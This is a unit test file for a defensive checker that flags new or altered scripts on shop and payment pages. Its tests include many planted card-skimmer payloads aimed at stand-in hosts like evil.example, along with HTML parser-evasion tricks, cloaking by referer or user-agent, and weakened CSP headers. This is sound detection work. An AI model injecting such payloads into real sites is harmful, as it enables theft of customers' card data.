"""Unit tests for page_script_check.py. They only talk to a web server on 127.0.0.1."""
from __future__ import annotations

import contextlib
import http.server
import io
import json
import pathlib
import re
import socket
import ssl
import tempfile
import threading
import time
import unittest
from typing import Callable
from unittest import mock

import page_script_check
from page_script_check import DANGER, CSP, OK, UNKNOWN, WARNING, PageReader, absolute, limits_scripts, read_approved, read_config, visit

TEMPLATES = pathlib.Path(__file__).resolve().parents[2] / "templates"
Reply = tuple[int, dict[str, str], bytes]


class Site(http.server.BaseHTTPRequestHandler):
    replies: dict[str, Reply | Callable[[dict[str, str]], Reply]] = {}
    seen: list[tuple[str, dict[str, str]]] = []

    def do_GET(self) -> None:
        headers = {name.lower(): value for name, value in self.headers.items()}
        self.seen.append((f"{self.command} {self.path}", headers))
        reply = self.replies.get(self.path, (404, {}, b"not found"))
        status, extra, body = reply(headers) if callable(reply) else reply
        self.close_connection = True
        self.send_response(status)
        for name, value in ({"Content-Length": str(len(body))} | extra).items():
            self.send_header(name, value)
        self.end_headers()
        self.wfile.write(body)

    do_POST = do_HEAD = do_GET

    def log_message(self, *_args: object) -> None:
        pass


class WithSite(unittest.TestCase):
    @classmethod
    def setUpClass(cls) -> None:
        cls.server = http.server.ThreadingHTTPServer(("127.0.0.1", 0), Site)
        cls.thread = threading.Thread(target=cls.server.serve_forever, kwargs={"poll_interval": 0.05})
        cls.thread.start()
        cls.port = cls.server.server_address[1]
        cls.base = f"http://127.0.0.1:{cls.port}"

    @classmethod
    def tearDownClass(cls) -> None:
        cls.server.shutdown()
        cls.thread.join()
        cls.server.server_close()

    def setUp(self) -> None:
        Site.seen.clear()
        Site.replies = {}
        folder = tempfile.TemporaryDirectory()
        self.addCleanup(folder.cleanup)
        self.config = pathlib.Path(folder.name) / "c.json"
        # Windows tries ::1 for localhost first and waits two seconds
        lookup = socket.getaddrinfo
        ipv4 = mock.patch("socket.getaddrinfo", lambda host, *args, **kw: lookup("127.0.0.1" if host == "localhost" else host, *args, **kw))
        ipv4.start()
        self.addCleanup(ipv4.stop)


def quiet_main(main: Callable[[list[str]], int], *argv: str) -> tuple[int, str]:
    out = io.StringIO()
    with contextlib.redirect_stdout(out), contextlib.redirect_stderr(out):
        code = main(list(argv))
    return code, out.getvalue()


def html(body: str, **headers: str) -> Reply:
    return 200, {name.replace("_", "-"): value for name, value in headers.items()}, body.encode()


PAY = '<script src="/shop.js"></script><script src="https://js.pay.example.net/v1.js"></script><script>start(1)</script><form action="/pay">'
STRICT = "script-src 'self' https://js.pay.example.net"


class TestChecks(WithSite):
    def setUp(self) -> None:
        super().setUp()
        self.list = self.config.with_suffix(".approved.json")
        self.pay = {"name": "결제", "url": f"{self.base}/pay", "payment": True}
        self.home = {"name": "첫 화면", "url": f"{self.base}/", "payment": False}
        self.write(self.pay, self.home)
        Site.replies = {"/pay": html(self.local(PAY)), "/": html(self.local(PAY)), "/shop.js": (200, {}, b"shop()"), "/v1.js": (200, {}, b"pay()")}

    def local(self, text: str) -> str:
        """The payment company is the same server under its other name: another host for the tool."""
        return text.replace("https://js.pay.example.net", f"http://localhost:{self.port}")

    def write(self, *pages: dict) -> None:
        config = {"allowed_hosts": ["127.0.0.1"], "script_hosts": ["localhost"], "pages": pages}
        self.config.write_text(json.dumps(config), encoding="utf-8")

    def check(self) -> tuple[int, str]:
        return quiet_main(page_script_check.main, str(self.config))

    def approve(self, answer: str | type[BaseException] = "yes") -> tuple[int, str]:
        with mock.patch("builtins.input", side_effect=[answer]):
            return quiet_main(page_script_check.main, str(self.config), "--approve")

    def change(self, path: str, reply: str) -> tuple[int, str]:
        """Approve the normal site, then plant something."""
        self.assertEqual(self.approve()[0], 0)
        Site.replies[path] = html(self.local(reply))
        return self.check()

    def test_an_approved_page_passes_until_something_changes(self) -> None:
        code, output = self.approve()
        self.assertEqual(code, 0, output)
        for shown in ("/shop.js", "start(1)", "/pay", "CSP 가 없습니다"):  # the person has to see what is approved
            self.assertIn(shown, output)
        code, output = self.check()
        self.assertEqual(code, 0, output)
        self.assertIn("모두 2건: 통과 2", output)
        self.assertEqual({method.partition(" ")[0] for method, _ in Site.seen}, {"GET"})
        self.assertEqual([path for path, _ in Site.seen].count("GET /shop.js"), 2)  # once for each of the two runs
        self.assertFalse(any({"cookie", "authorization"} & headers.keys() for _, headers in Site.seen))

    def test_a_skimmer_in_the_payment_page_is_blocked(self) -> None:
        for planted in (
            '<script src="https://cdn.evil.example/a.js"></script>', "<script>send(card)</script>", '<script src="/new.js"></script>',
            '<img src=x onerror="send(card)">', '<iframe src="https://evil.example/card"></iframe>', '<iframe srcdoc="<script>x()</script>">',
            '<form action="https://evil.example/">', '<button formaction="https://evil.example/">', '<base href="https://evil.example/">',
            '<meta http-equiv="refresh" content="0;url=https://evil.example/">', '<a href=" java&#10;script:send(card)">',
            '<svg><script href="https://evil.example/a.js"></svg>', "<script/src=//evil.example/a.js></script>", "<script/>send(card)</script>",
            '<script type="importmap">{"imports":{"a":"https://evil.example/a.js"}}</script>', "<!--><script>send(card)</script>-->", "<![CDATA[><script>send(card)</script>]]>",
            '<script src="https://evil.example/a.js" src="/shop.js"></script>',
        ):
            self.list.unlink(missing_ok=True)
            Site.replies["/pay"] = html(self.local(PAY))
            code, output = self.change("/pay", planted + PAY)
            self.assertEqual(code, 1, planted)
            self.assertIn("[위험] 결제: 목록에 없는", output, planted)
            self.assertIn("[통과] 첫 화면", output)

    def test_on_other_pages_a_new_host_is_blocked_and_our_own_new_script_is_a_warning(self) -> None:
        self.assertIn("[위험] 첫 화면", self.change("/", '<script src="https://evil.example/a.js"></script>' + PAY)[1])
        Site.replies["/"] = html(self.local('<script src="/menu.js"></script>' + PAY))
        Site.replies["/menu.js"] = html("menu()")
        code, output = self.check()
        self.assertEqual(code, 1)
        self.assertIn("[주의] 첫 화면: 목록에 없는 스크립트", output)
        self.assertNotIn("위험]", output)

    def test_something_that_only_some_visitors_see_is_blocked_on_every_page(self) -> None:
        self.assertEqual(self.approve()[0], 0)
        planted, normal = html(self.local("<script>robot()</script>" + PAY)), html(self.local(PAY))
        for who, test in (("검색에서 온 방문자", lambda h: "google" in h.get("referer", "")), ("휴대전화", lambda h: "Mobile" in h["user-agent"])):
            Site.replies["/"] = lambda headers, test=test: planted if test(headers) else normal
            code, output = self.check()
            self.assertEqual(code, 1)
            self.assertRegex(output, rf"\[위험\] 첫 화면: .*robot\(\).*{who}\)")
        # A planted page is often shown once per address, so the visitor from the search engine comes first
        Site.seen.clear()
        self.check()
        self.assertIn("referer", Site.seen[0][1])

    def test_changed_contents_of_a_script(self) -> None:
        self.assertEqual(self.approve()[0], 0)
        Site.replies["/v1.js"] = (200, {}, b"pay();send(card)")
        code, output = self.check()
        self.assertEqual(code, 1)
        self.assertIn("[위험] 결제: 스크립트의 내용이 바뀌었습니다", output)
        self.assertIn("[주의] 첫 화면: 스크립트의 내용이 바뀌었습니다", output)
        for broken in ((404, {}, b""), (302, {"Location": "https://evil.example/"}, b""), (200, {"Content-Length": "99"}, b"pay()")):
            Site.replies["/v1.js"] = broken
            self.assertIn("[확인 못함] 결제: 스크립트를 받지 못했습니다", self.check()[1])

    def test_scripts_are_downloaded_from_listed_hosts_only(self) -> None:
        Site.replies["/pay"] = html(f'<script src="http://127.0.0.2:{self.port}/other.js"></script>')
        code, output = self.approve()
        self.assertEqual(code, 1)
        self.assertIn("script_hosts 에 127.0.0.2", output)
        self.assertFalse(self.list.exists())
        self.assertFalse([path for path, _ in Site.seen if "other" in path])

    def test_values_that_differ_on_every_visit_do_not_hide_a_change(self) -> None:
        count = iter(range(10**9, 2 * 10**9))

        def page(code: str) -> Callable[[dict], Reply]:
            return lambda _headers: html(f'<script src="/shop.js?v={next(count)}"></script><script>token="{next(count):032x}";{code}</script>'
                                         f'<form action="/pay;jsessionid={next(count)}">')
        Site.replies["/pay"] = page("host='203.0.113.5'")
        # Our server does not know shop.js?v=..., and this test is about the page
        with mock.patch.object(page_script_check, "read_scripts", return_value=({}, [])):
            self.assertEqual(self.approve()[0], 0)
            code, output = self.check()
            self.assertEqual(code, 0, output)
            for changed in ("host='203.0.113.6'", "host='203.0.113.5';send(card)"):
                Site.replies["/pay"] = page(changed)
                self.assertIn("[위험] 결제: 목록에 없는 화면 안에 적힌 스크립트", self.check()[1])
        # A script that was the same for everybody is compared exactly, tokens included
        self.list.unlink()
        Site.replies["/pay"] = html('<script>wallet="abcdefghij0123456789"</script>')
        self.assertEqual(self.approve()[0], 0)
        Site.replies["/pay"] = html('<script>wallet="zzzzzzzzzz0123456789"</script>')
        self.assertIn("[위험] 결제", self.check()[1])
        # Also when only phones get it
        for wallet, expected in (("abcdefghij0123456789", 0), ("zzzzzzzzzz0123456789", 1)):
            Site.replies["/pay"] = lambda h, wallet=wallet: html(f'<script>wallet="{wallet}"</script>' if "Mobile" in h["user-agent"] else "<p>")
            if not expected:
                self.assertEqual(self.approve()[0], 0)
            self.assertEqual(self.check()[0], expected)

    def test_tokens_and_times_of_common_programs_are_no_alarm(self) -> None:
        count = iter(range(100, 999))

        def page(rest: str) -> Callable[[dict], Reply]:
            def reply(_headers: dict) -> Reply:
                n = next(count)
                return html(f'<script>jwt="eyJhbGci{n}.eyJzdWIi{n}.sig_{n}";now="2027-01-02T12:00:00.{n}Z";{rest}</script>'
                            f'<iframe src="/window?token=abcdefghijklmnop{n}">')
            return reply
        Site.replies["/pay"] = page("pay()")
        self.assertEqual(self.approve()[0], 0)
        code, output = self.check()
        self.assertEqual(code, 0, output)
        Site.replies["/pay"] = page("send(card)")
        self.assertIn("[위험] 결제: 목록에 없는 화면 안에 적힌 스크립트", self.check()[1])

    def test_a_clock_in_the_page_that_looks_the_same_during_one_quick_run(self) -> None:
        count = iter(range(10**9, 2 * 10**9))
        Site.replies["/pay"] = lambda _h: html(f"<script>now={next(count)}</script>")
        self.assertEqual(self.approve()[0], 0)
        Site.replies["/pay"] = html("<script>now=1999999999</script>")  # all three visits in the same second
        code, output = self.check()
        self.assertEqual(code, 0, output)
        Site.replies["/pay"] = html("<script>now=1999999999;send(card)</script>")
        self.assertIn("[위험] 결제", self.check()[1])

    def test_a_script_inside_of_its_address_can_be_approved(self) -> None:
        Site.replies["/pay"] = html('<script src="data:text/javascript;base64,YSgp"></script>')
        code, output = self.approve()
        self.assertEqual(code, 0, output)
        self.assertEqual(self.check()[0], 0)
        Site.replies["/pay"] = html('<script src="data:text/javascript;base64,Yigp"></script>')
        self.assertIn("[위험] 결제: 목록에 없는 스크립트", self.check()[1])

    def test_a_script_that_changes_only_for_visitors_of_a_page(self) -> None:
        self.assertEqual(self.approve()[0], 0)
        Site.replies["/v1.js"] = lambda h: (200, {}, b"pay();send(card)" if h.get("referer") == f"{self.base}/" else b"pay()")
        self.assertIn("[위험] 결제: 스크립트의 내용이 바뀌었습니다", self.check()[1])

    def test_approving_says_which_scripts_are_compared_by_address_only(self) -> None:
        Site.replies["/"] = html('<script src="https://tag.example.org/t.js"></script>')
        self.assertRegex(self.approve()[1], "알림: 첫 화면.*주소만 비교합니다: tag.example.org")
        code, output = self.check()
        self.assertEqual(code, 0, output)
        self.assertNotIn("tag.example.org", output)

    def test_a_damaged_list_is_named_and_says_what_to_do(self) -> None:
        self.list.write_text("", encoding="utf-8")
        for code, output in (self.check(), self.approve()):
            self.assertEqual(code, 2)
            self.assertIn("c.approved.json", output)
            self.assertIn("사본으로", output)

    def test_a_redirect_for_phones_can_be_approved_and_a_new_one_is_blocked(self) -> None:
        def page(target: str) -> Callable[[dict], Reply]:
            return lambda h: (302, {"Location": target}, b"") if "Mobile" in h["user-agent"] else html(self.local(PAY))
        Site.replies["/"] = page("https://m.shop.example.com/?a=1")
        self.assertIn("m.shop.example.com", self.approve()[1])
        self.assertEqual(self.check()[0], 0)
        Site.replies["/"] = page("https://evil.example/?token=abc")
        code, output = self.check()
        self.assertEqual(code, 1)
        self.assertIn("[위험] 첫 화면: 목록에 없는 다른 주소로 보내는 곳: https://evil.example/", output)
        self.assertNotIn("abc", output)
        Site.replies["/"] = (302, {"Location": "/login"}, b"")  # nobody sees the page: nothing was checked
        self.assertIn("[확인 못함] 첫 화면: 다른 주소로만", self.check()[1])

    def test_a_page_that_cannot_be_read_is_no_pass_and_cannot_be_approved(self) -> None:
        self.assertEqual(self.approve()[0], 0)
        before = self.list.read_bytes()
        for broken in ((403, {}, b"robot?"), (500, {}, b""), (200, {"Content-Length": "9999"}, b"<p>"), (200, {"Content-Encoding": "gzip"}, b"x"),
                       (200, {}, "<script>a()</script>".encode("utf-16")), (200, {}, b"<![x[ <script>a()</script>")):
            Site.replies["/pay"] = broken
            code, output = self.check()
            self.assertEqual(code, 1, broken)
            self.assertNotIn("[통과] 결제", output)
            if b"<![" not in broken[2]:  # depends on the Python version: not readable, or different
                self.assertIn("[확인 못함] 결제", output)
                self.assertEqual(self.approve()[0], 1)
        self.assertEqual(self.list.read_bytes(), before)
        # An empty page or a "you are a robot" page with status 200 lacks what was approved
        Site.replies["/pay"] = html("<p>blocked</p>")
        self.assertIn("[주의] 결제: 승인한 것이 보이지 않습니다", self.check()[1])

    def test_only_a_person_who_types_yes_approves(self) -> None:
        for answer in ("", "no", "y", EOFError):
            self.assertEqual(self.approve(answer)[0], 1)
            self.assertFalse(self.list.exists())
        code, output = self.check()
        self.assertEqual(code, 2)
        self.assertIn("--approve", output)
        self.assertEqual(self.approve(" YES ")[0], 0)
        with mock.patch("builtins.input") as asked:  # nothing new: nothing to ask
            self.assertEqual(quiet_main(page_script_check.main, str(self.config), "--approve")[0], 0)
        asked.assert_not_called()

    def test_a_page_that_was_never_approved_is_unknown(self) -> None:
        self.assertEqual(self.approve()[0], 0)
        self.write(self.pay, self.home, {"name": "새 화면", "url": f"{self.base}/new", "payment": False})
        Site.replies["/new"] = html("<p>")
        code, output = self.check()
        self.assertEqual(code, 1)
        self.assertIn("[확인 못함] 새 화면: 아직 승인하지 않은", output)
        self.assertEqual(self.approve()[0], 0)
        self.assertEqual(self.check()[0], 0)

    def test_a_lost_policy_is_reported(self) -> None:
        Site.replies["/pay"] = html(self.local(PAY), Content_Security_Policy=STRICT)
        self.assertNotIn("알림", self.approve()[1])
        self.assertEqual(self.check()[0], 0)
        for weaker in ({}, {"Content_Security_Policy": STRICT + " 'unsafe-inline'"}, {"Content_Security_Policy_Report_Only": STRICT}):
            Site.replies["/pay"] = html(self.local(PAY), **weaker)
            code, output = self.check()
            self.assertEqual(code, 1)
            self.assertIn("[위험] 결제: 스크립트를 제한하던 CSP", output)

    def test_text_from_the_page_cannot_forge_our_output(self) -> None:
        code, output = self.change("/pay", '<script>x()\n[통과] 결제: \x1b[2K\u202e</script><script src="/a\n[통과].js\x1b[2K"></script>' + PAY)
        self.assertEqual(code, 1)
        self.assertNotIn("\x1b", output)
        self.assertNotIn("\u202e", output)
        self.assertFalse([line for line in output.splitlines() if line.startswith("[통과] 결제")])

    def test_certificates_are_checked(self) -> None:
        with mock.patch("http.client.HTTPSConnection") as connection:
            broken = ssl.SSLCertVerificationError("expired")
            broken.verify_message = "certificate has expired"
            connection.return_value.request.side_effect = broken
            self.assertIn("certificate has expired", visit("https://shop.example.com/", {"shop.example.com"}, {}))
        context = connection.call_args.kwargs["context"]
        self.assertEqual((context.verify_mode, context.check_hostname), (ssl.CERT_REQUIRED, True))


class TestReading(unittest.TestCase):
    def test_addresses_are_read_as_a_browser_reads_them(self) -> None:
        base = "https://shop.example.com/a/"
        for value, expected in (
            ("b.js", "https://shop.example.com/a/b.js"), (r"\\evil.example\x.js", "https://evil.example/x.js"),
            (r"/\evil.example/x.js", "https://evil.example/x.js"), ("////evil.example/x.js", "https://evil.example/x.js"),
            ("ht\ntps://evil.example/", "https://evil.example/"), ("/x.js;jsessionid=AB12?v=1", "https://shop.example.com/x.js?v=1"),
            ("/가.js", "https://shop.example.com/%EA%B0%80.js"), ("http://[broken", "http://[broken"),
        ):
            self.assertEqual(absolute(base, value), expected)

    def test_korean_encodings_and_data_blocks(self) -> None:
        reader = PageReader("https://shop.example.com/")
        reader.feed("<title>결제</title><script src='/a.js'>".encode("cp949").decode("utf-8", "surrogateescape"))
        reader.feed('</script><script type="application/ld+json">{"price": 1}</script>')
        reader.close()
        self.assertEqual(list(reader.found), ["script https://shop.example.com/a.js"])

    def test_tags_that_a_browser_sees_and_python_does_not(self) -> None:
        evil = '<script src="//evil.example/a.js"></script>'
        for page in (
            f"<svg><style>{evil}</style></svg>", f"<svg><title>{evil}</title></svg>", f"<style></style x>{evil}", f"<style></style/>{evil}",
            f'<script type="application/json">{{}}</script x>{evil}', f'<svg><script type="application/json">{evil}</script></svg>',
            f"<noscript><a x='</noscript>{evil}'></noscript>", f"<noscript></p x='</noscript>{evil}'>", f"<noscript></p x='</noscript>{evil}",
            f"<noscript><script></noscript>{evil}", f"<textarea><a x='</textarea>{evil}'>", f"<a x=='>{evil}'>",
            '<svg><style><image onerror="send(card)"></style></svg>', '<svg><a><animate attributeName="href" values="x;javascript:send(card)"/></a></svg>',
        ):
            reader = PageReader("https://shop.example.com/")
            reader.feed(page)
            reader.close()
            self.assertTrue(reader.found, page)
        reader = PageReader("https://shop.example.com/")
        reader.feed('<style>a > b { content: "<" }</style><a href="/list?only=1&amp;online=2" title="1 < 2">a</a><p>if a < b and on sale = yes</p>')
        reader.close()
        self.assertEqual(reader.found, {})

    def test_a_long_row_of_spaces_does_not_stop_the_check(self) -> None:
        start = time.monotonic()
        reader = PageReader("https://shop.example.com/")
        reader.feed(f'<meta http-equiv="refresh" content="{" " * 1500}"><meta http-equiv="refresh" content="0; \n url = /x">')
        self.assertEqual(list(reader.found), ["refresh https://shop.example.com/x"])
        self.assertLess(time.monotonic() - start, 2)

    def test_which_policies_really_limit_scripts(self) -> None:
        for policy in ("script-src 'self'", "default-src 'none'", "script-src 'nonce-abc' 'unsafe-inline'", "script-src 'nonce-a' 'strict-dynamic' https: 'unsafe-inline'",
                       "SCRIPT-SRC 'self' https://*.pay.example.net"):
            self.assertTrue(limits_scripts([policy]), policy)
            self.assertTrue(limits_scripts(["img-src *", policy]))
        for policy in ("", "img-src 'self'", "upgrade-insecure-requests", "script-src *", "script-src 'self' https:", "script-src 'self' data:",
                       "script-src 'self' 'unsafe-inline'", "script-src 'self'; script-src-elem *", "script-src *; script-src 'self'",
                       "script-src 'self'; script-src-attr 'unsafe-inline'", "script-src https://*", "script-src *.net", "script-src *:443"):
            self.assertFalse(limits_scripts([policy]), policy)

    def test_the_nginx_example_passes_our_own_check(self) -> None:
        text = (TEMPLATES / "nginx" / "checkout-csp.conf").read_text(encoding="utf-8")
        policy = ""
        for value in re.findall(r'^\s*set \$csp "(.*)";$', text, re.MULTILINE):
            policy = value.replace("$csp", policy)
        self.assertTrue(limits_scripts([policy]), policy)
        for rule in ("connect-src", "form-action", "frame-src", "base-uri 'none'", "object-src 'none'", "report-uri", "report-to"):
            self.assertIn(rule, policy)
        self.assertNotIn("unsafe", policy)
        # A browser sends many reports at once, and nginx can only write down what fits into the buffer
        self.assertEqual(re.findall(r"client_(?:max_body|body_buffer)_size\s+(\w+);", text), ["32k", "32k"])


class TestSettings(unittest.TestCase):
    PAGE = {"name": "x", "url": "https://shop.example.com/", "payment": True}

    def test_the_example_is_valid(self) -> None:
        config = read_config((TEMPLATES / "sme-ops" / "page-scripts.example.json").read_text(encoding="utf-8"))
        self.assertTrue(config["pages"][0]["payment"])

    def test_wrong_settings_are_refused(self) -> None:
        good = {"allowed_hosts": ["shop.example.com"], "pages": [self.PAGE]}
        read_config(json.dumps(good))
        for change in ({"pages": []}, {"pages": [self.PAGE] * 2}, {"pages": None}, {"allowed_hosts": []}, {"allowed_hosts": "shop.example.com"},
                       {"script_hosts": [None]}, {"script_host": ["x"]}, {"pages": [{**self.PAGE, "payment": "false"}]}, {"pages": [{**self.PAGE, "payment": None}]},
                       {"pages": [{"name": "x", "url": self.PAGE["url"]}]}, {"pages": [{**self.PAGE, "url": "http://shop.example.com/"}]},
                       {"pages": [{**self.PAGE, "url": "https://js.pay.example.net/"}], "script_hosts": ["js.pay.example.net"]},
                       {"pages": [{**self.PAGE, "url": f"https://shop.example.com/{i}"} for i in range(51)]}):
            with self.assertRaises(ValueError, msg=change):
                read_config(json.dumps({**good, **change}))
        for text in ("", "[]", "null", "{", '{"pages": [], "pages": []}', '{"pages": ' + "[" * 200_000):
            with self.assertRaises(ValueError):
                read_config(text)

    def test_a_damaged_list_is_refused(self) -> None:
        read_approved(json.dumps({"u": {"seen": {"컴퓨터": {CSP: ""}}, "contents": {}}}))
        for entry in (None, [], {}, {"seen": {}}, {"seen": [], "contents": {}}, {"seen": {"컴퓨터": ["script x"]}, "contents": {}},
                      {"seen": {"컴퓨터": {"script x": None}}, "contents": {}}, {"seen": {"컴퓨터": {"other x": ""}}, "contents": {}}):
            with self.assertRaises(ValueError, msg=entry):
                read_approved(json.dumps({"u": entry}))

    def test_levels_are_different_words(self) -> None:
        self.assertEqual(len({OK, DANGER, WARNING, UNKNOWN}), 4)


if __name__ == "__main__":
    unittest.main()
